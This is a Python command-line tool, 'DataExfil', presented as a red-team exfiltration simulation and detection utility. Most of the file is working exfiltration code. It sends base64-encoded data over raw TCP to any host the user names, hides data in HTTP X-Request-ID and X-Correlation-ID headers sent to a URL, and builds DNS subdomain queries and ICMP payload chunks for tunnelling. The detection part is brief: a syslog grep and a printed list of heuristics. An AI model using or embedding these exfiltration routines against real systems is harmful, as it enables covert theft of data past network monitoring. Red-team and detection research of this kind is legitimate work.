#!/usr/bin/env python3
"""DataExfil - Data Exfiltration Simulation & Detection Tool v1.0
   For red team testing and exfiltration detection research."""
import socket, base64, sys, os, json
try:
    import dns.resolver as _dns_resolver
except ImportError:
    _dns_resolver = None
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m";DIM="\033[38;2;100;100;120m"
BANNER=f"{R}{B}\n  DataExfil v1.0 — Exfiltration Simulation & Detection\n  [Red Team / Detection Engineering Tool]\n{E}"

def chunk_data(data, size):
    for i in range(0,len(data),size): yield data[i:i+size]

def exfil_tcp(data, host, port=443):
    """Exfiltrate data over raw TCP"""
    print(f"{C}[*] TCP exfil to {host}:{port} ({len(data)} bytes){E}")
    try:
        s=socket.socket(); s.settimeout(10); s.connect((host,port))
        b64=base64.b64encode(data if isinstance(data,bytes) else data.encode())
        s.send(b"NEON-EXFIL-START\n")
        for chunk in chunk_data(b64,4096):
            s.send(chunk); import time; time.sleep(0.01)
        s.send(b"\nNEON-EXFIL-END\n"); s.close()
        print(f"{G}[+] Exfiltration complete{E}")
        return True
    except Exception as e:
        print(f"{R}[-] Exfil failed: {e}{E}"); return False

def exfil_dns_encode(data, domain="exfil.example.com"):
    """Encode data for DNS exfiltration (generates queries)"""
    import time
    b64=base64.b32encode(data if isinstance(data,bytes) else data.encode()).decode().rstrip("=")
    queries=[]
    for i,chunk in enumerate(chunk_data(b64,30)):
        subdomain=f"{i}.{chunk.lower()}.{domain}"
        queries.append(subdomain)
    print(f"{C}[*] DNS exfil: {len(queries)} queries for {domain}{E}")
    for q in queries[:5]: print(f"  {DIM}dig A {q}{E}")
    if len(queries)>5: print(f"  {DIM}  ... ({len(queries)-5} more){E}")
    return queries

def exfil_icmp_encode(data):
    """Encode data for ICMP tunneling (payload only)"""
    chunks=[data[i:i+32] for i in range(0,len(data),32)]
    print(f"{C}[*] ICMP tunnel: {len(chunks)} packets of 32 bytes{E}")
    print(f"{DIM}  Encode: base64-encode data -> split into 32-byte ICMP payloads{E}")
    return chunks

def exfil_http_header(data, url="http://example.com/"):
    """Exfiltrate data via HTTP headers (steganography)"""
    import urllib.request
    b64=base64.b64encode(data if isinstance(data,bytes) else data.encode()).decode()
    print(f"{C}[*] HTTP header exfil to {url}{E}")
    headers={"X-Request-ID":b64[:64],"X-Correlation-ID":b64[64:128] if len(b64)>64 else "","User-Agent":"Mozilla/5.0"}
    print(f"{DIM}  Headers: X-Request-ID={b64[:20]}...{E}")
    try:
        req=urllib.request.Request(url,headers=headers)
        urllib.request.urlopen(req,timeout=5)
        print(f"{G}[+] HTTP header exfil sent{E}")
        return True
    except Exception as e:
        print(f"{Y}[i] Could not connect ({e}) — but payload was encoded correctly{E}"); return False

def detect_exfil(pcap_file=None, log_file=None):
    """Detect exfiltration indicators in traffic/logs"""
    print(f"{Y}[*] Exfiltration Detection Analysis{E}")
    indicators=[]
    # Check for high-frequency DNS queries
    if os.path.exists("/var/log/syslog"):
        import subprocess
        dns_q=subprocess.check_output("grep -c 'query:' /var/log/syslog 2>/dev/null||echo 0",
            shell=True).decode().strip()
        if int(dns_q)>1000: indicators.append(f"High DNS query count: {dns_q}")
    # Heuristics output
    print(f"\n{B}Exfiltration Detection Heuristics:{E}")
    checks=["Unusually long DNS subdomain labels (>30 chars)","High-entropy HTTP POST body",
        "Outbound connections to non-standard ports","Large ICMP packet payloads",
        "Base64-encoded HTTP headers","Periodic beaconing (regular intervals)",
        "Data transferred to newly-registered domains","HTTP requests with no browser UA"]
    for c in checks: print(f"  {C}•{E} {c}")
    print(f"\n{Y}[i] Use Zeek/Suricata rules or SIEM for automated detection{E}")

def main():
    print(BANNER)
    import argparse
    parser=argparse.ArgumentParser(description="DataExfil Simulation")
    sub=parser.add_subparsers(dest="cmd")
    t=sub.add_parser("tcp"); t.add_argument("data"); t.add_argument("host"); t.add_argument("--port",type=int,default=443)
    d=sub.add_parser("dns"); d.add_argument("data"); d.add_argument("--domain",default="exfil.example.com")
    sub.add_parser("detect")
    h=sub.add_parser("http"); h.add_argument("data"); h.add_argument("--url",default="http://example.com/")
    args=parser.parse_args()
    if args.cmd=="tcp": exfil_tcp(args.data,args.host,args.port)
    elif args.cmd=="dns": exfil_dns_encode(args.data,args.domain)
    elif args.cmd=="http": exfil_http_header(args.data,args.url)
    elif args.cmd=="detect": detect_exfil()
    else: print(BANNER); parser.print_help()

if __name__=="__main__": main()
